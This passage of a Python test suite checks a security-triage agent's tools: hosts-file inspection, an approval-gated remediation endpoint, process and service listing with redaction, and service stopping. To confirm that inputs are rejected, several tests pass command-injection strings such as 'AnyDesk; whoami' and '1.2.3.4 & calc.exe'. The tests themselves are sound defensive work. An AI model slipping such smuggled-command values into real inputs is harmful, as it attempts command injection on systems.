    assert res["events"][0]["artifact"] == r"C:\Users\<REDACTED>\AppData\Local\Temp\stage.exe"
    assert res["events"][1]["artifact"] == r"\Device\HarddiskVolume3\Users\<REDACTED>\Downloads\loader.exe"


def test_inspect_hosts_file_parses_loopback_vs_non_loopback_in_memory(monkeypatch):
    import builtins
    import io

    # 1. Clean hosts file with comments, blank lines, and standard loopback entries
    clean_hosts = (
        "# Copyright (c) Microsoft Corp.\n"
        "\n"
        "127.0.0.1       localhost\n"
        "::1             localhost # IPv6 loopback\n"
    )
    real_open = builtins.open

    def fake_open_clean(path, *args, **kwargs):
        if str(path) == agent_tools.HOSTS_FILE_PATH:
            return io.StringIO(clean_hosts)
        return real_open(path, *args, **kwargs)

    monkeypatch.setattr(builtins, "open", fake_open_clean)
    res_clean = agent_tools.execute_read_only_tool("inspect_hosts_file", {})
    assert "error" not in res_clean
    assert res_clean["exists"] is True
    assert res_clean["total_active_entries"] == 2
    assert res_clean["non_loopback_count"] == 0
    assert res_clean["suspicious_count"] == 0
    assert res_clean["is_clean"] is True

    # 2. Hosts file with a non-loopback redirection (in-memory only, never written to disk)
    modified_hosts = (
        "# Test hosts sample\n"
        "127.0.0.1 localhost\n"
        "198.51.100.77 portal.example.test\n"
    )

    def fake_open_mod(path, *args, **kwargs):
        if str(path) == agent_tools.HOSTS_FILE_PATH:
            return io.StringIO(modified_hosts)
        return real_open(path, *args, **kwargs)

    monkeypatch.setattr(builtins, "open", fake_open_mod)
    res_mod = agent_tools.execute_read_only_tool("inspect_hosts_file", {})
    assert res_mod["exists"] is True
    assert res_mod["total_active_entries"] == 2
    assert res_mod["non_loopback_count"] == 1
    assert res_mod["suspicious_count"] == 1
    assert res_mod["is_clean"] is False
    assert res_mod["suspicious_entries"][0]["ip"] == "198.51.100.77"
    assert res_mod["suspicious_entries"][0]["hostnames"] == ["portal.example.test"]


def test_execute_approved_hitl_action_security_guardrails_and_mocked_success(monkeypatch):
    import subprocess as _subprocess

    # 1. NEVER registered as an LLM read-only callable tool
    assert "execute_approved_hitl_action" not in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "execute_approved_action" not in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "block_ip_firewall" not in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "terminate_process" not in agent_tools.READ_ONLY_TOOL_REGISTRY
    assert "disable_scheduled_task" not in agent_tools.READ_ONLY_TOOL_REGISTRY

    # 2. Rejects approved=False or missing approved (HTTP 400)
    r_no_approve = client.post(
        "/api/v1/ai/execute-approved-action",
        json={"action_type": "block_ip_firewall", "target": "198.51.100.42", "approved": False},
    )
    assert r_no_approve.status_code == 400

    # 3. Rejects unknown action_type (HTTP 400)
    r_bad_action = client.post(
        "/api/v1/ai/execute-approved-action",
        json={"action_type": "run_powershell", "target": "whoami", "approved": True},
    )
    assert r_bad_action.status_code == 400

    # 4. Rejects loopback, unspecified, multicast, invalid, and injection IPs (HTTP 400)
    for bad_ip in ("127.0.0.1", "::1", "0.0.0.0", "224.0.0.1", "not-an-ip", "1.2.3.4 & calc.exe"):
        r_ip = client.post(
            "/api/v1/ai/execute-approved-action",
            json={"action_type": "block_ip_firewall", "target": bad_ip, "approved": True},
        )
        assert r_ip.status_code == 400, f"Expected 400 for IP {bad_ip!r}"

    # 5. Rejects protected/current/parent PIDs (HTTP 400)
    for bad_pid in (0, 4, -1, os.getpid(), os.getppid(), "not-a-pid"):
        r_pid = client.post(
            "/api/v1/ai/execute-approved-action",
            json={"action_type": "terminate_process", "target": bad_pid, "approved": True},
        )
        assert r_pid.status_code == 400, f"Expected 400 for PID {bad_pid!r}"

    # 6. Rejects protected core system process by name (HTTP 400)
    class _ProtectedProc:
        def __init__(self, pid):
            self.pid = pid

        def name(self):
            return "lsass.exe"

        def terminate(self):
            raise AssertionError("terminate() must NEVER be called for protected processes")

    monkeypatch.setattr(agent_tools.psutil, "Process", _ProtectedProc)
    r_lsass = client.post(
        "/api/v1/ai/execute-approved-action",
        json={"action_type": "terminate_process", "target": 650, "approved": True},
    )
    assert r_lsass.status_code == 400

    # 7. Rejects unsafe scheduled task names (HTTP 400)
    for bad_task in ("", "task & whoami", "task; calc", "-leadingdash", "..\\escape", "a" * 201):
        r_task = client.post(
            "/api/v1/ai/execute-approved-action",
            json={"action_type": "disable_scheduled_task", "target": bad_task, "approved": True},
        )
        assert r_task.status_code == 400, f"Expected 400 for task {bad_task!r}"

    # 8. Succeeds cleanly with mocked subprocess.run and psutil.Process for valid inputs
    executed_cmds = []

    def fake_run(cmd, **kwargs):
        assert kwargs.get("shell") is False
        assert kwargs.get("timeout") == 15
        executed_cmds.append(cmd)
        return _subprocess.CompletedProcess(cmd, 0, stdout="Ok.", stderr="")

    monkeypatch.setattr(agent_tools.subprocess, "run", fake_run)

    r_ok_ip = client.post(
        "/api/v1/ai/execute-approved-action",
        json={"action_type": "block_ip_firewall", "target": "198.51.100.42", "approved": True},
    )
    assert r_ok_ip.status_code == 200
    body_ip = r_ok_ip.json()
    assert body_ip["success"] is True
    assert body_ip["action_type"] == "block_ip_firewall"
    assert body_ip["target"] == "198.51.100.42"
    assert executed_cmds[-1] == [
        "netsh",
        "advfirewall",
        "firewall",
        "add",
        "rule",
        "name=DFIR_Triage_Block_198.51.100.42",
        "dir=out",
        "action=block",
        "remoteip=198.51.100.42",
    ]

    r_ok_task = client.post(
        "/api/v1/ai/execute-approved-action",
        json={"action_type": "disable_scheduled_task", "target": r"\Custom\SuspiciousUpdater", "approved": True},
    )
    assert r_ok_task.status_code == 200
    body_task = r_ok_task.json()
    assert body_task["success"] is True
    assert body_task["action_type"] == "disable_scheduled_task"
    assert executed_cmds[-1] == ["schtasks", "/Change", "/TN", r"\Custom\SuspiciousUpdater", "/DISABLE"]

    terminated_pids = []

    class _MockSafeProc:
        def __init__(self, pid):
            self.pid = pid

        def name(self):
            return "suspicious_dropper.exe"

        def terminate(self):
            terminated_pids.append(self.pid)

    monkeypatch.setattr(agent_tools.psutil, "Process", _MockSafeProc)
    r_ok_proc = client.post(
        "/api/v1/ai/execute-approved-action",
        json={"action_type": "terminate_process", "target": 99442, "approved": True},
    )
    assert r_ok_proc.status_code == 200
    body_proc = r_ok_proc.json()
    assert body_proc["success"] is True
    assert body_proc["action_type"] == "terminate_process"
    assert body_proc["target"] == "99442"
    assert terminated_pids == [99442]


def test_inspect_live_processes_and_services_filters_masks_and_survives_access_denied(monkeypatch):
    import psutil as _psutil

    class _FakeProc:
        def __init__(self, info=None, fail=False):
            self._info = info
            self._fail = fail

        @property
        def info(self):
            if self._fail:
                raise _psutil.AccessDenied(pid=4)
            return self._info

    class _FakeSvc:
        def __init__(self, name="", display_name="", status="", start_type="", fail=False):
            self._name = name
            self._display_name = display_name
            self._status = status
            self._start_type = start_type
            self._fail = fail

        def name(self):
            if self._fail:
                raise _psutil.AccessDenied()
            return self._name

        def display_name(self):
            return self._display_name

        def status(self):
            return self._status

        def start_type(self):
            return self._start_type

    fake_procs = [
        _FakeProc(fail=True),
        _FakeProc(
            info={
                "pid": 14220,
                "name": "AnyDesk.exe",
                "exe": r"C:\Users\VictimAli\AppData\Local\AnyDesk\AnyDesk.exe",
                "status": "running",
            }
        ),
        _FakeProc(
            info={
                "pid": 880,
                "name": "notepad.exe",
                "exe": r"C:\Windows\System32\notepad.exe",
                "status": "running",
            }
        ),
    ]

    fake_svcs = [
        _FakeSvc(fail=True),
        _FakeSvc(
            name="AnyDesk",
            display_name="AnyDesk Service",
            status="running",
            start_type="automatic",
        ),
        _FakeSvc(
            name="Spooler",
            display_name="Print Spooler",
            status="running",
            start_type="automatic",
        ),
    ]

    monkeypatch.setattr(agent_tools.psutil, "process_iter", lambda attrs=None: iter(fake_procs))
    monkeypatch.setattr(agent_tools.psutil, "win_service_iter", lambda: iter(fake_svcs), raising=False)

    res = agent_tools.execute_read_only_tool("inspect_live_processes_and_services", {"query": "anydesk"})
    assert "error" not in res
    assert res["query"] == "anydesk"
    assert res["total_matching_processes"] == 1
    assert res["total_matching_services"] == 1
    assert len(res["processes"]) == 1
    assert len(res["services"]) == 1

    proc = res["processes"][0]
    assert proc["pid"] == 14220
    assert proc["name"] == "AnyDesk.exe"
    assert proc["status"] == "running"
    assert "VictimAli" not in proc["exe"]
    assert proc["exe"] == r"C:\Users\<REDACTED>\AppData\Local\AnyDesk\AnyDesk.exe"

    svc = res["services"][0]
    assert svc["name"] == "AnyDesk"
    assert svc["display_name"] == "AnyDesk Service"
    assert svc["status"] == "running"
    assert svc["start_type"] == "automatic"


def test_stop_service_resolves_display_name_survives_access_denied_and_blocks_injection(monkeypatch):
    import subprocess as _subprocess
    import psutil as _psutil

    class _FakeSvc:
        def __init__(self, name="", display_name="", fail=False):
            self._name = name
            self._display_name = display_name
            self._fail = fail

        def name(self):
            if self._fail:
                raise _psutil.AccessDenied()
            return self._name

        def display_name(self):
            return self._display_name

    fake_svcs = [
        _FakeSvc(fail=True),
        _FakeSvc(name="Spooler", display_name="Print Spooler"),
        _FakeSvc(name="AnyDesk", display_name="AnyDesk Service"),
        _FakeSvc(name="WinDefend", display_name="Windows Defender Antivirus Service"),
    ]
    monkeypatch.setattr(agent_tools.psutil, "win_service_iter", lambda: iter(fake_svcs), raising=False)

    executed_cmds = []

    def fake_run(cmd, **kwargs):
        assert kwargs.get("shell") is False
        executed_cmds.append(cmd)
        return _subprocess.CompletedProcess(cmd, 0, stdout="STOP_PENDING", stderr="")

    monkeypatch.setattr(agent_tools.subprocess, "run", fake_run)

    # 1. DisplayName "AnyDesk Service" resolves to true internal Name "AnyDesk"
    res = agent_tools.execute_remediation_action("stop_service", {"service_name": "AnyDesk Service"})
    assert res["success"] is True
    assert executed_cmds[-1] == ["sc", "stop", "AnyDesk"]
    assert "AnyDesk" in res["message"]
    assert "AnyDesk Service" in res["message"]

    # 2. Protected core service cannot be bypassed via DisplayName
    res_prot = agent_tools.execute_remediation_action(
        "stop_service", {"service_name": "Windows Defender Antivirus Service"}
    )
    assert res_prot["success"] is False
    assert "protected" in res_prot["message"].lower()
    assert len(executed_cmds) == 1

    # 3. Shell metacharacters are strictly rejected before resolution or subprocess invocation
    for bad_name in ("AnyDesk; whoami", "AnyDesk & calc.exe", "AnyDesk | dir", "AnyDesk`id`", "AnyDesk\nwhoami"):
        res_bad = agent_tools.execute_remediation_action("stop_service", {"service_name": bad_name})
        assert res_bad["success"] is False, f"Expected refusal for {bad_name!r}"
    assert len(executed_cmds) == 1
